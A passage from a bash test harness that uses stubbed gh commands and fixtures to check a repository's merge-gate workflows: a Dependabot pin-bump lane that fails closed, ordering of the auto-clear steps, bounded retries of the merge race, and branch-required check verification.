    : >"$LANE_DIR/gh.log"
    rm -f "$LANE_DIR/comment-writes"
    env PATH="$LANE_DIR/bin:$PATH" LANE_LOG="$LANE_DIR/gh.log" LANE_DIR="$LANE_DIR" \
        LANE_COMMENTS="$1" LANE_PAIR="$2" LANE_MODE="$3" EVIDENCE="$4" \
        GH_TOKEN=fake PR_NUMBER=1 REPO=owner/repo HEAD_SHA="$PIN_HEAD" BASE_SHA="$PIN_BASE" \
        bash "$LANE_DIR/step.sh" >"$LANE_DIR/out" 2>"$LANE_DIR/err"
  }
  LANE_EVIDENCE=$(cat "$PIN_DIR/last.json" 2>/dev/null || true)
  if ! jq -e '.exempt == true' <<<"$LANE_EVIDENCE" >/dev/null 2>&1; then
    # Re-derive a known-exempt report for the harness.
    pin_case "harness evidence: the real pin bump is exempt" 0 exempt "1 pin(s)" \
      "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok >/dev/null
    LANE_EVIDENCE=$(cat "$PIN_DIR/last.json")
  fi
  LANE_MARKER="<!-- mergepath-dependabot-pin-bump:v1 verified-head=$PIN_HEAD verified-base=$PIN_BASE -->"
  : >"$LANE_DIR/no-comments.txt"
  printf '%s\n' "some earlier comment" "$LANE_MARKER" >"$LANE_DIR/marker-present.txt"
  jq -n --arg h "$PIN_HEAD" --arg b "$PIN_BASE" '{head:$h,base:$b}' >"$LANE_DIR/pair-current.json"
  jq -n --arg h "$PIN_OTHER" --arg b "$PIN_BASE" '{head:$h,base:$b}' >"$LANE_DIR/pair-moved.json"
  printf '{"head":"nope","base":"%s"}\n' "$PIN_BASE" >"$LANE_DIR/pair-malformed.json"

  if run_lane "$LANE_DIR/no-comments.txt" "$LANE_DIR/pair-current.json" ok "$LANE_EVIDENCE" \
     && grep -Fq "$LANE_MARKER" "$LANE_DIR/comment-writes" \
     && grep -Fq 'signature verified' "$LANE_DIR/comment-writes" \
     && grep -Fq 'codex-feedback-archive-relay.yml' "$LANE_DIR/comment-writes" \
     && [ "$(grep -c -- '---' "$LANE_DIR/comment-writes")" -eq 1 ] \
     && ! grep -Eq 'remove-label|DELETE' "$LANE_DIR/gh.log"; then
    pass "diagnostic step posts one marker comment naming the pair, the provenance and the pinned file, and touches no label"
  else
    fail "diagnostic step did not publish as expected (out=$(cat "$LANE_DIR/out") err=$(cat "$LANE_DIR/err") log=$(cat "$LANE_DIR/gh.log"))"
  fi
  if run_lane "$LANE_DIR/no-comments.txt" "$LANE_DIR/pair-current.json" comment-refused "$LANE_EVIDENCE" \
     && [ ! -f "$LANE_DIR/comment-writes" ] \
     && grep -Fq '::warning::Could not publish optional pin-bump diagnostic marker.' "$LANE_DIR/out" \
     && [ "$(grep -c '^pr comment ' "$LANE_DIR/gh.log")" -eq 1 ]; then
    pass "diagnostic comment refusal warns once without failing a valid pin-bump lane"
  else
    fail "optional diagnostic refusal changed the valid lane verdict (out=$(cat "$LANE_DIR/out") err=$(cat "$LANE_DIR/err"))"
  fi
  if run_lane "$LANE_DIR/marker-present.txt" "$LANE_DIR/pair-current.json" ok "$LANE_EVIDENCE" \
     && [ ! -f "$LANE_DIR/comment-writes" ]; then
    pass "diagnostic step is idempotent per verified pair"
  else
    fail "diagnostic step re-posted or failed with a marker already present (err=$(cat "$LANE_DIR/err"))"
  fi
  if run_lane "$LANE_DIR/no-comments.txt" "$LANE_DIR/pair-moved.json" ok "$LANE_EVIDENCE" \
     && [ ! -f "$LANE_DIR/comment-writes" ] && grep -Fq 'moved from' "$LANE_DIR/out"; then
    pass "diagnostic step skips a stale pair without writing"
  else
    fail "diagnostic step wrote or failed on a moved pair (out=$(cat "$LANE_DIR/out") err=$(cat "$LANE_DIR/err"))"
  fi
  set +e
  run_lane "$LANE_DIR/no-comments.txt" "$LANE_DIR/pair-current.json" pair-read-fails "$LANE_EVIDENCE"; rc_read=$?
  run_lane "$LANE_DIR/no-comments.txt" "$LANE_DIR/pair-malformed.json" ok "$LANE_EVIDENCE"; rc_malformed=$?
  run_lane "$LANE_DIR/no-comments.txt" "$LANE_DIR/pair-current.json" ok '{"exempt":false}'; rc_evidence=$?
  set -e
  if [ "$rc_read" -ne 0 ] && [ "$rc_malformed" -ne 0 ] && [ "$rc_evidence" -ne 0 ] && [ ! -f "$LANE_DIR/comment-writes" ]; then
    pass "diagnostic step fails closed on an unreadable pair, a malformed pair, or non-exempt evidence, without writing"
  else
    fail "diagnostic step did not fail closed (read=$rc_read malformed=$rc_malformed evidence=$rc_evidence)"
  fi

  # auto-clear: both clearing loops consult the lane before the merge gate.
  for job in evaluate-and-clear scheduled-sweep; do
    LOOP=$(yq -r ".jobs.\"$job\".steps[] | select(.run != null) | select(.run | test(\"codex-review-check.sh \\\"\\\\\$PR\\\"\")) | .run" "$AUTO_CLEAR_WORKFLOW")
    if [ -z "$LOOP" ]; then
      fail "auto-clear $job: could not locate the clearing loop step"
      continue
    fi
    helper_line=$(grep -n 'bash scripts/workflow/dependabot_pin_bump_exemption.sh' <<<"$LOOP" | head -1 | cut -d: -f1)
    gate_line=$(grep -n 'scripts/codex-review-check.sh "$PR"' <<<"$LOOP" | head -1 | cut -d: -f1)
    retract_line=$(grep -n -- '--retract-unsafe-only "$PR" "$REPO"' <<<"$LOOP" | head -1 | cut -d: -f1)
    fence_line=$(grep -n -F "live_pair=\$(GH_TOKEN=\"\$WORKFLOW_TOKEN\" gh api \"repos/\$REPO/pulls/\$PR\"" <<<"$LOOP" | head -1 | cut -d: -f1)
    delete_line=$(grep -n -- '-X DELETE -i --silent' <<<"$LOOP" | head -1 | cut -d: -f1)
    if [ -n "$helper_line" ] && [ -n "$gate_line" ] && [ -n "$delete_line" ] \
       && [ "$helper_line" -lt "$gate_line" ] && [ "$gate_line" -lt "$delete_line" ] \
       && [ -n "$retract_line" ] && [ -n "$fence_line" ] \
       && [ "$retract_line" -lt "$fence_line" ] && [ "$fence_line" -lt "$delete_line" ] \
       && grep -Fq "proven_pair=\$(jq -r '[.head, .base] | @tsv' <<<\"\$PIN_JSON\")" <<<"$LOOP" \
       && grep -Fq '[ "$live_pair" != "$proven_pair" ]' <<<"$LOOP" \
       && grep -Fq 'PIN_JSON=$(GH_TOKEN="$WORKFLOW_TOKEN" bash scripts/workflow/dependabot_pin_bump_exemption.sh' <<<"$LOOP" \
       && grep -Fq -- '--repo "$REPO" --pr "$PR" --head "$LANE_HEAD" --base "$LANE_BASE" --config "$LANE_POLICY")' <<<"$LOOP" \
       && ! grep -Fq -- '--config .github/review-policy.yml)' <<<"$LOOP" \
       && grep -Fq 'gate_source=dependabot-pin-bump' <<<"$LOOP" \
       && grep -Fq 'mergepath-dependabot-pin-bump:v1 verified-head=' <<<"$LOOP"; then
      pass "auto-clear $job: runs the trusted pin-bump helper under the workflow token before the merge gate, re-fences the proven pair before the DELETE, and attributes the removal to the lane"
    else
      fail "auto-clear $job: the pin-bump lane must run before codex-review-check.sh, re-fence before the DELETE, and read the governing base policy (helper=$helper_line gate=$gate_line retract=$retract_line fence=$fence_line delete=$delete_line)"
    fi
    # The governing policy is the live base's, and only a policy-applied label
    # is the lane's to clear: both are established BEFORE the helper runs.
    policy_line=$(grep -n 'bash scripts/workflow/resolve_base_policy.sh' <<<"$LOOP" | head -1 | cut -d: -f1)
    owner_line=$(grep -n 'gh api --paginate "repos/$REPO/issues/$PR/timeline"' <<<"$LOOP" | head -1 | cut -d: -f1)
    triple_line=$(grep -n -F 'LANE_TRIPLE=$(GH_TOKEN="$WORKFLOW_TOKEN" gh api "repos/$REPO/pulls/$PR"' <<<"$LOOP" | head -1 | cut -d: -f1)
    owner_line=$(grep -n 'LANE_OWNER=$(lane_latest_label_event)' <<<"$LOOP" | head -1 | cut -d: -f1)
    if [ -n "$triple_line" ] && [ -n "$policy_line" ] && [ -n "$owner_line" ] && [ -n "$helper_line" ] \
       && [ "$triple_line" -lt "$policy_line" ] && [ "$policy_line" -lt "$owner_line" ] && [ "$owner_line" -lt "$helper_line" ] \
       && grep -Fq -- '--repo "$REPO" --base-ref "$LANE_BASE_REF" --base-sha "$LANE_BASE"' <<<"$LOOP" \
       && grep -Fq -- '--default-branch "$DEFAULT_BRANCH" --default-config .github/review-policy.yml' <<<"$LOOP" \
       && ! grep -Fq -- 'resolve_base_policy.sh --repo "$REPO" --pr' <<<"$LOOP" \
       && grep -Fq "[ \"\$LANE_OWNER\" != 'labeled:github-actions[bot]' ]" <<<"$LOOP" \
       && grep -Fq '"\(.event):\(.actor.login // "<unknown>")"' <<<"$LOOP"; then
      pass "auto-clear $job: captures one live pair, resolves the policy at that base, and requires a policy-applied label before consulting the lane"
    else
      fail "auto-clear $job: must capture the live triple first, resolve the base policy pinned to it, and check the latest label event before the helper (triple=$triple_line policy=$policy_line owner=$owner_line helper=$helper_line)"
    fi
    # The resolver's default-base shortcut returns the checkout's own policy
    # and ignores --base-sha unless --materialize-default is passed, so the
    # pin is only real with that flag on the SAME call (round-4 finding).
    resolver_call=$(awk '/LANE_POLICY=\$\(GH_TOKEN="\$WORKFLOW_TOKEN" bash scripts\/workflow\/resolve_base_policy.sh/{f=1} f{print} f && /\)[[:space:]]*$/{exit}' <<<"$LOOP")
    if grep -Fq -- '--base-sha "$LANE_BASE"' <<<"$resolver_call" \
       && grep -Fq -- '--materialize-default' <<<"$resolver_call"; then
      pass "auto-clear $job: the base policy is materialized at the captured base SHA, including for a default-branch base"
    else
      fail "auto-clear $job: the resolver call must pass --materialize-default with --base-sha, or a default-base PR is judged by the checkout's policy: $resolver_call"
    fi
    # Non-Dependabot PRs short-circuit from the same single PR read, before
    # the policy materialization and the timeline read, so the sweep spends
    # no extra installation-token reads on ordinary labeled PRs.
    author_line=$(grep -n -F "elif [ \"\$LANE_AUTHOR\" != 'dependabot[bot]' ]; then" <<<"$LOOP" | head -1 | cut -d: -f1)
    if grep -Fq "[.head.sha, .base.sha, .base.ref, .user.login] | @tsv" <<<"$LOOP" \
       && [ -n "$author_line" ] && [ -n "$triple_line" ] && [ -n "$policy_line" ] \
       && [ "$triple_line" -lt "$author_line" ] && [ "$author_line" -lt "$policy_line" ]; then
      pass "auto-clear $job: a non-Dependabot PR leaves the lane from the single PR read, before any policy or timeline read"
    else
      fail "auto-clear $job: the author check must come from the captured PR read and precede the policy materialization (triple=$triple_line author=$author_line policy=$policy_line)"
    fi
    # The pre-delete fence re-reads BOTH the pair (against the captured one)
    # and the label ownership.
    fence_owner_line=$(grep -n 'live_owner=$(lane_latest_label_event)' <<<"$LOOP" | head -1 | cut -d: -f1)
    if [ -n "$fence_owner_line" ] && [ -n "$fence_line" ] && [ -n "$delete_line" ] \
       && [ "$fence_line" -lt "$fence_owner_line" ] && [ "$fence_owner_line" -lt "$delete_line" ] \
       && grep -Fq "[ \"\$live_owner\" != 'labeled:github-actions[bot]' ]" <<<"$LOOP" \
       && grep -Fq 'captured_pair=$(printf '"'"'%s\t%s'"'"' "$LANE_HEAD" "$LANE_BASE")' <<<"$LOOP" \
       && grep -Fq '[ "$live_pair" != "$captured_pair" ]' <<<"$LOOP"; then
      pass "auto-clear $job: the pre-delete fence re-reads the pair against the captured one and the label ownership"
    else
      fail "auto-clear $job: the pre-delete fence must re-check both the captured pair and the label ownership (fence=$fence_line owner=$fence_owner_line delete=$delete_line)"
    fi
    STEP_ENV=$(yq -r ".jobs.\"$job\".steps[] | select(.run != null) | select(.run | test(\"codex-review-check.sh \\\"\\\\\$PR\\\"\")) | .env.DEFAULT_BRANCH // \"\"" "$AUTO_CLEAR_WORKFLOW")
    if [ "$STEP_ENV" = '${{ github.event.repository.default_branch }}' ]; then
      pass "auto-clear $job: the clearing step exports DEFAULT_BRANCH for the base-pinned policy resolution"
    else
      fail "auto-clear $job: DEFAULT_BRANCH env missing on the clearing step (got '$STEP_ENV')"
    fi
    # rc 3 → infra sentinel; rc 1 → ordinary merge-gate evaluation.
    arm=$(awk '/case "\$pin_rc" in/{f=1} f{print} f && /^[[:space:]]*esac[[:space:]]*$/{exit}' <<<"$LOOP")
    if grep -Fq 'rc=3' <<<"$arm" && grep -Fq 'rc=0' <<<"$arm" \
       && awk '/^[[:space:]]*1\)/{f=1} f && /codex-review-check.sh "\$PR"/{found=1} f && /;;/{exit} END{exit found?0:1}' <<<"$arm"; then
      pass "auto-clear $job: an unreachable lane verdict is an infrastructure error and a not-applicable verdict falls through to the merge gate"
    else
      fail "auto-clear $job: pin_rc mapping is wrong: $arm"
    fi
  done
else
  echo "SKIP: workflow wiring assertions (yq or a workflow is unavailable)"
fi

# ---------------------------------------------------------------------------
# #2932: transient failures in the merge job must be retried, not final.
#
# (a) require_current_head_checks_success tolerates a short run of
#     consecutive rc=3 ("could not read") results from the verifier, resets
#     the run on any successful read, and still fails closed on a persistent
#     read failure.
# (b) The --auto arm retries GitHub's "Base branch was modified" race a
#     bounded number of times, re-reading the exact-head approval before
#     every attempt, and never retries any other error.
#
# Both run the live workflow text: (a) extracts the function, (b) the
# retry loop between its AUTO_MAX_ATTEMPTS assignment and its `done`.
# ---------------------------------------------------------------------------
RETRY_DIR="$WORK/retry-2932"
mkdir -p "$RETRY_DIR/bin" "$RETRY_DIR/repo/scripts"
cat >"$RETRY_DIR/bin/gh" <<'SHIM'
#!/usr/bin/env bash
# pr view → the pinned head. pr merge → pop the next scripted outcome.
case "$1 $2" in
  "pr view") printf '%s\n' "retry-head" ;;
  "pr merge")
    printf '%s\n' "$*" >>"$RETRY_DIR/merge.log"
    line=$(head -n 1 "$RETRY_DIR/merge-script"); sed -i.bak 1d "$RETRY_DIR/merge-script"
    case "$line" in
      ok) exit 0 ;;
      *) printf '%s\n' "$line" >&2; exit 1 ;;
    esac
    ;;
  *) echo "retry gh shim: unexpected $*" >&2; exit 97 ;;
esac
SHIM
chmod +x "$RETRY_DIR/bin/gh"

# #2722: the plural waiter resolves the branch's required contexts through
# scripts/lib/branch-requirements.sh before it polls. This stub stands in for
# the resolver: it logs the token and arguments it was called with and prints
# BR_STUB_JSON_FILE (default: a known, empty requirement list). Its comment
# names branchProtectionRule and requiredStatusChecks, which the workflow
# requires the resolver to read (#2614, and the classic App identity of the
# wave audit of 04d0c824); pass "stale" to write a copy without them.
write_stub_branch_lib() {  # <repo dir> [stale]
  mkdir -p "$1/scripts/lib"
  if [ "${2:-}" = stale ]; then
    printf '%s\n' '# A resolver older than #2614.' >"$1/scripts/lib/branch-requirements.sh"
  else
    printf '%s\n' '# Test stub; the real resolver reads branchProtectionRule (#2614) and its requiredStatusChecks.' >"$1/scripts/lib/branch-requirements.sh"
  fi
  cat >>"$1/scripts/lib/branch-requirements.sh" <<'LIB'
br_required_checks() {
  printf '%s|%s %s\n' "${GH_TOKEN:-<unset>}" "$1" "$2" >>"${BR_STUB_LOG:-/dev/null}"
  if [ -n "${BR_STUB_JSON_LATE:-}" ] && [ "$(wc -l <"${BR_STUB_LOG:-/dev/null}")" -gt 1 ]; then
    cat "$BR_STUB_JSON_LATE"
  elif [ -n "${BR_STUB_JSON_FILE:-}" ]; then
    cat "$BR_STUB_JSON_FILE"
  else
    printf '%s\n' '{"state":"known","partial":false,"contexts":[],"requirements":[],"classic_source":"configuration","surfaces":["classic","rulesets"],"errors":[]}'
  fi
}
LIB
}
write_stub_branch_lib "$RETRY_DIR/repo"
# The verifier stub pops one exit status per poll from verify-script.
cat >"$RETRY_DIR/repo/scripts/required-head-checks.sh" <<'STUB'
#!/usr/bin/env bash
rc=$(head -n 1 "$RETRY_DIR/verify-script"); sed -i.bak 1d "$RETRY_DIR/verify-script"
echo "verify poll rc=$rc" >>"$RETRY_DIR/verify.log"
exit "${rc:-9}"
STUB

{
  extract_function report_required_contexts_refusal
  extract_function refuse_if_label_held
  extract_function resolve_branch_requirements
  extract_function require_current_head_checks_success
} >"$RETRY_DIR/wait.sh"
if grep -Fq 'HEAD_CHECKS_MAX_INFRA_ERRORS' "$RETRY_DIR/wait.sh"; then
  pass "#2932: extracted the live plural check waiter"
else
  fail "#2932: could not extract require_current_head_checks_success with its infra-error budget"
fi

run_wait() {
  printf '%s\n' "$@" >"$RETRY_DIR/verify-script"
  : >"$RETRY_DIR/verify.log"
  ( cd "$RETRY_DIR/repo" && PATH="$RETRY_DIR/bin:$PATH" RETRY_DIR="$RETRY_DIR" \
      PR_URL=https://example.invalid/pr/1 GITHUB_REPOSITORY=o/r \
      TEST_CHECK_POLL_SECONDS=0 TEST_CHECK_WAIT_SECONDS=60 \
      bash -c '. "$1"; require_current_head_checks_success; echo "MERGEABLE $CURRENT_HEAD_SHA"' _ "$RETRY_DIR/wait.sh" ) 2>&1
}

out=$(run_wait 3 1 3 0) && rc=0 || rc=$?
if [ "$rc" -eq 0 ] && grep -Fq 'MERGEABLE retry-head' <<<"$out" && [ "$(wc -l <"$RETRY_DIR/verify.log")" -eq 4 ]; then
  pass "#2932: isolated rc=3 reads are retried and the wait still ends green"
else
  fail "#2932: an isolated rc=3 read must be polled through (rc=$rc): $out"
fi

out=$(run_wait 1 3 3 1 3 3 0) && rc=0 || rc=$?
if [ "$rc" -eq 0 ] && grep -Fq 'MERGEABLE' <<<"$out"; then
  pass "#2932: a successful read resets the consecutive rc=3 budget"
else
  fail "#2932: the infra-error run must reset on a successful read (rc=$rc): $out"
fi

out=$(run_wait 3 3 3 0) && rc=0 || rc=$?
if [ "$rc" -ne 0 ] && ! grep -Fq 'MERGEABLE' <<<"$out" \
   && grep -Fq 'failed closed (rc=3, 3 consecutive read failures)' <<<"$out"; then
  pass "#2932: a persistent rc=3 still fails closed"
else
  fail "#2932: three consecutive rc=3 reads must fail closed (rc=$rc): $out"
fi

out=$(run_wait 2 0) && rc=0 || rc=$?
if [ "$rc" -ne 0 ] && grep -Fq 'failed closed (rc=2)' <<<"$out"; then
  pass "#2932: a non-infra error status is still fatal on first sight"
else
  fail "#2932: rc=2 must still fail closed immediately (rc=$rc): $out"
fi

# (b) The --auto retry loop, run with stubbed hold and approval reads.
awk '/^[[:space:]]*AUTO_MAX_ATTEMPTS=/{f=1} f{print} f && /^[[:space:]]*done[[:space:]]*$/{exit}' \
  "$WORKFLOW" >"$RETRY_DIR/auto-loop.sh"
if grep -Fq 'gh pr merge --squash --auto' "$RETRY_DIR/auto-loop.sh" \
   && grep -Fq 'require_exact_head_approval "$CURRENT_HEAD_SHA"' "$RETRY_DIR/auto-loop.sh" \
   && grep -Fq 'verify_required_checks_now "$CURRENT_HEAD_SHA"' "$RETRY_DIR/auto-loop.sh"; then
  pass "#2932: extracted the live --auto retry loop"
else
  fail "#2932: could not extract the --auto retry loop"
fi

run_auto() {
  printf '%s\n' "$@" >"$RETRY_DIR/merge-script"
  : >"$RETRY_DIR/merge.log"; : >"$RETRY_DIR/approval.log"; : >"$RETRY_DIR/verify-now.log"
  ( PATH="$RETRY_DIR/bin:$PATH" RETRY_DIR="$RETRY_DIR" AUTHOR_MERGE_TOKEN=t \
      PR_URL=https://example.invalid/pr/1 CURRENT_HEAD_SHA=retry-head AUTO_MERGE_RETRY_SECONDS=0 \
      bash -c 'set -e
        has_human_hold() { [ -n "${HOLD_AFTER:-}" ] && [ "$(wc -l <"$RETRY_DIR/merge.log")" -ge "$HOLD_AFTER" ]; }
        require_exact_head_approval() { echo "$1" >>"$RETRY_DIR/approval.log"; }
        verify_required_checks_now() {
          echo "$1" >>"$RETRY_DIR/verify-now.log"
          if [ -n "${REFUSE_VERIFY_AFTER:-}" ] && [ "$(wc -l <"$RETRY_DIR/verify-now.log")" -gt "$REFUSE_VERIFY_AFTER" ]; then
            echo "verify refused"; exit 1
          fi
        }
        . "$1"; echo "AUTO_RC=$AUTO_RC"' _ "$RETRY_DIR/auto-loop.sh" ) 2>&1
}
RACE='GraphQL: Base branch was modified. Review and try the merge again. (mergePullRequest)'

out=$(run_auto "$RACE" ok)
if grep -Fq 'AUTO_RC=0' <<<"$out" && [ "$(wc -l <"$RETRY_DIR/merge.log")" -eq 2 ] \
   && [ "$(wc -l <"$RETRY_DIR/approval.log")" -eq 2 ] \
   && [ "$(grep -c '^retry-head$' "$RETRY_DIR/verify-now.log")" -eq 2 ] \
   && grep -Fq -- '--match-head-commit retry-head' "$RETRY_DIR/merge.log"; then
  pass "#2932: 'Base branch was modified' is retried, re-reading the approval and re-verifying the head before each attempt"
else
  fail "#2932: the base-modified race must be retried with an approval re-read: $out"
fi

out=$(run_auto "$RACE" "$RACE" "$RACE" ok)
if grep -Fq 'AUTO_RC=1' <<<"$out" && [ "$(wc -l <"$RETRY_DIR/merge.log")" -eq 3 ]; then
  pass "#2932: the retry is bounded at AUTO_MERGE_MAX_ATTEMPTS (default 3)"
else
  fail "#2932: the --auto retry must stop after 3 attempts: $out"
fi

out=$(run_auto 'GraphQL: Resource not accessible by personal access token' ok)
if grep -Fq 'AUTO_RC=1' <<<"$out" && [ "$(wc -l <"$RETRY_DIR/merge.log")" -eq 1 ]; then
  pass "#2932: any other --auto error is not retried"
else
  fail "#2932: a non-race error must surface on the first attempt: $out"
fi

out=$(HOLD_AFTER=1 run_auto "$RACE" ok) && rc=0 || rc=$?
if [ "$rc" -eq 0 ] && grep -Fq 'human-hold before the --auto retry' <<<"$out" \
   && ! grep -Fq 'AUTO_RC=' <<<"$out" && [ "$(wc -l <"$RETRY_DIR/merge.log")" -eq 1 ]; then
  pass "#2932: a human-hold added between attempts stops the retry"
else
  fail "#2932: the retry must re-read human-hold (rc=$rc): $out"
fi

# Wave audit of 04d0c824: a retry after a base-branch race re-verifies the
# requirements, checks and labels; a refusal there stops before the write.
out=$(REFUSE_VERIFY_AFTER=1 run_auto "$RACE" ok) && rc=0 || rc=$?
if [ "$rc" -ne 0 ] && grep -Fq 'verify refused' <<<"$out" && ! grep -Fq 'AUTO_RC=' <<<"$out" \
   && [ "$(wc -l <"$RETRY_DIR/merge.log")" -eq 1 ]; then
  pass "wave audit: a retry whose re-verification refuses issues no further merge"
else
  fail "wave audit: the --auto retry must re-verify before each attempt (rc=$rc): $out"
fi

# ---------------------------------------------------------------------------
# #2722 (1): scripts/required-head-checks.sh --branch-requirements judges each
# rule of a `known` br_required_checks result on the head, through the real
# reducer, with a PATH-shimmed gh serving already-projected fixtures.
# ---------------------------------------------------------------------------
RHC_DIR="$WORK/rhc-2722"
RHC_SHA=dddddddddddddddddddddddddddddddddddddddd
mkdir -p "$RHC_DIR/bin"
cat >"$RHC_DIR/bin/gh" <<'SHIM'
#!/usr/bin/env bash
set -euo pipefail
printf '%s\n' "$*" >>"$RHC_LOG"
name=""
for a in "$@"; do case "$a" in check_name=*) name=${a#check_name=} ;; esac; done
case "$1 ${2:-}" in
  "api repos/owner/repo") echo main ;;
  "api repos/owner/repo/contents/"*) echo "gh: Not Found (HTTP 404)" >&2; exit 1 ;;
  "api repos/owner/repo/actions/runs?head_sha=$RHC_SHA&per_page=100") cat "$RHC_DIR/suites.jsonl" ;;
  "api repos/owner/repo/commits/$RHC_SHA/statuses?per_page=100") cat "$RHC_DIR/statuses.jsonl" ;;
  "api --method")
    [ "$4" = "repos/owner/repo/commits/$RHC_SHA/check-runs" ] || { echo "gh shim: unexpected check-run path: $*" >&2; exit 91; }
    jq -c --arg n "$name" 'select(.name == $n)' "$RHC_DIR/runs.jsonl" ;;
  *) echo "gh shim: unexpected command: $*" >&2; exit 93 ;;
esac
SHIM
chmod +x "$RHC_DIR/bin/gh"
printf '%s\n' '{"suite":1,"wf":10}' '{"suite":2,"wf":20}' '{"suite":3,"wf":30}' >"$RHC_DIR/suites.jsonl"

rhc_run() {  # <requirements json|-> ; fixtures already written; prints output, sets RHC_RC
  : >"$RHC_DIR/gh.log"
  local args=(--repo owner/repo --verify --sha "$RHC_SHA")
  if [ "$1" != - ]; then
    printf '%s\n' "$1" >"$RHC_DIR/requirements.json"
    args+=(--branch-requirements "$RHC_DIR/requirements.json")
  fi
  set +e
  RHC_OUT=$(PATH="$RHC_DIR/bin:$PATH" RHC_LOG="$RHC_DIR/gh.log" RHC_DIR="$RHC_DIR" RHC_SHA="$RHC_SHA" \
    bash "$ROOT/scripts/required-head-checks.sh" "${args[@]}" 2>&1)
  RHC_RC=$?
  set -e
}
rhc_run_line() {  # <name> <status> <conclusion> <suite> <app> [started_at]
  jq -nc --arg n "$1" --arg s "$2" --arg c "$3" --argjson suite "$4" --argjson app "$5" --arg t "${6:-2026-11-01T00:00:00Z}" \
    '{name:$n, status:$s, conclusion:(if $c == "" then null else $c end), suite:$suite, started_at:$t, app:$app}'
}
known_reqs() {  # <requirement json>... -> a known br_required_checks result
  jq -nc --argjson reqs "$(printf '%s\n' "$@" | jq -s '.')" \
    '{state:"known", partial:false, contexts:($reqs | map(.context) | unique), requirements:$reqs,
      classic_source:"configuration", surfaces:["classic","rulesets"], errors:[]}'
}
REQ_CODEX='{"context":"Codex P1 unresolved threads","app_id":null}'
REQ_LABEL='{"context":"Label Gate","app_id":null}'
REQ_PINNED='{"context":"Pinned gate","app_id":"999"}'
ALL_REQS=$(known_reqs "$REQ_CODEX" "$REQ_LABEL" "$REQ_PINNED")

# Green: lint and Codex P1 as check runs, Label Gate as a legacy status only,
# the pinned rule satisfied by its own app's run.
{
  rhc_run_line lint completed success 1 15368
  rhc_run_line "Codex P1 unresolved threads" completed success 2 15368
  rhc_run_line "Pinned gate" completed success 3 999
} >"$RHC_DIR/runs.jsonl"
printf '%s\n' '{"context":"Label Gate","state":"success","id":5}' >"$RHC_DIR/statuses.jsonl"
rhc_run "$ALL_REQS"
if [ "$RHC_RC" -eq 0 ] \
   && grep -Fq 'OK   lint' <<<"$RHC_OUT" \
   && grep -Fq 'OK   Codex P1 unresolved threads (required by the branch rules)' <<<"$RHC_OUT" \
   && grep -Fq 'OK   Label Gate (required by the branch rules)' <<<"$RHC_OUT" \
   && grep -Fq 'OK   Pinned gate (required by the branch rules, app 999)' <<<"$RHC_OUT" \
   && grep -Fq 'check_name=Codex P1 unresolved threads' "$RHC_DIR/gh.log"; then
  pass "#2722: every branch rule green (check run, legacy status, app-pinned run) verifies, alongside the configured list"
else
  fail "#2722: all-green branch rules (rc=$RHC_RC): $RHC_OUT"
fi

# Absent: the merge-time state of #2722 path B. No run and no status for
# Codex P1, while everything else, lint included, is green.
{
  rhc_run_line lint completed success 1 15368
  rhc_run_line "Pinned gate" completed success 3 999
} >"$RHC_DIR/runs.jsonl"
rhc_run "$ALL_REQS"
if [ "$RHC_RC" -eq 1 ] \
   && grep -Fq 'WAIT Codex P1 unresolved threads (required by the branch rules) (absent)' <<<"$RHC_OUT" \
   && grep -Fq 'OK   lint' <<<"$RHC_OUT"; then
  pass "#2722: a branch-required context with no result on either surface is absent, and the verdict is not satisfied"
else
  fail "#2722: absent branch-required context (rc=$RHC_RC): $RHC_OUT"
fi

# The same head with no --branch-requirements is the pre-#2722 contract the
# other callers (agent-review.yml, approval continuation) keep: lint only.
rhc_run -
if [ "$RHC_RC" -eq 0 ] && ! grep -Fq 'branch rules' <<<"$RHC_OUT" \
   && ! grep -Fq 'statuses' "$RHC_DIR/gh.log"; then
  pass "#2722: without --branch-requirements the verifier still judges only the configured list"
else
  fail "#2722: the flag must be opt-in (rc=$RHC_RC): $RHC_OUT"
fi

# Pending, a pinned rule satisfied only by another app's run, and a legacy
# status failure beside a green check run of the same name.
{
  rhc_run_line lint completed success 1 15368
  rhc_run_line "Codex P1 unresolved threads" in_progress "" 2 15368
  rhc_run_line "Label Gate" completed success 2 15368
  rhc_run_line "Pinned gate" completed success 3 15368
} >"$RHC_DIR/runs.jsonl"
printf '%s\n' '{"context":"Label Gate","state":"success","id":5}' '{"context":"Label Gate","state":"failure","id":6}' >"$RHC_DIR/statuses.jsonl"
rhc_run "$ALL_REQS"
if [ "$RHC_RC" -eq 1 ] \
   && grep -Fq 'WAIT Codex P1 unresolved threads (required by the branch rules) (pending)' <<<"$RHC_OUT" \
   && grep -Fq 'WAIT Pinned gate (required by the branch rules, app 999) (absent)' <<<"$RHC_OUT" \
   && grep -Fq 'WAIT Label Gate (required by the branch rules) (failed)' <<<"$RHC_OUT"; then
  pass "#2722: in-flight runs are pending, another app cannot satisfy a pinned rule, and the newest failed status holds a green check run"
else
  fail "#2722: pending / pinned / two-surface cases (rc=$RHC_RC): $RHC_OUT"
fi

# Neutral and skipped check runs are green, as for the configured list.
{
  rhc_run_line lint completed success 1 15368
  rhc_run_line "Codex P1 unresolved threads" completed skipped 2 15368
  rhc_run_line "Label Gate" completed neutral 2 15368
  rhc_run_line "Pinned gate" completed success 3 999
} >"$RHC_DIR/runs.jsonl"
: >"$RHC_DIR/statuses.jsonl"
rhc_run "$ALL_REQS"
if [ "$RHC_RC" -eq 0 ]; then
  pass "#2722: skipped and neutral required check runs count as successful (the shared reducer's definition)"
else
  fail "#2722: skipped/neutral branch rules (rc=$RHC_RC): $RHC_OUT"
fi

# Indeterminate inputs: never read as "nothing required", and refused before
# any check-state read.
for bad in \
  '{"state":"unknown","partial":true,"contexts":[],"requirements":[],"surfaces":["rulesets"],"errors":["classic: x"]}' \
  '{"state":"known","requirements":[{"app_id":null}]}' \
  '{"state":"known","requirements":[{"context":"lint","app_id":7}]}' \
  '{"state":"known"}' \
  'not json'; do
  rhc_run "$bad"
  if [ "$RHC_RC" -eq 3 ] && grep -Fq 'not a known br_required_checks result' <<<"$RHC_OUT" \
     && ! grep -Fq 'check-runs' "$RHC_DIR/gh.log"; then
    pass "#2722: an indeterminate requirements file exits 3 before any check read: ${bad:0:40}"
  else
    fail "#2722: indeterminate requirements file must exit 3 (rc=$RHC_RC): $bad: $RHC_OUT"
  fi
done

# One check-run read per name per verification: a branch rule naming a
# configured check, or two rules naming one context, reuse the first listing.
{
  rhc_run_line lint completed success 1 15368
  rhc_run_line "Pinned gate" completed success 3 999
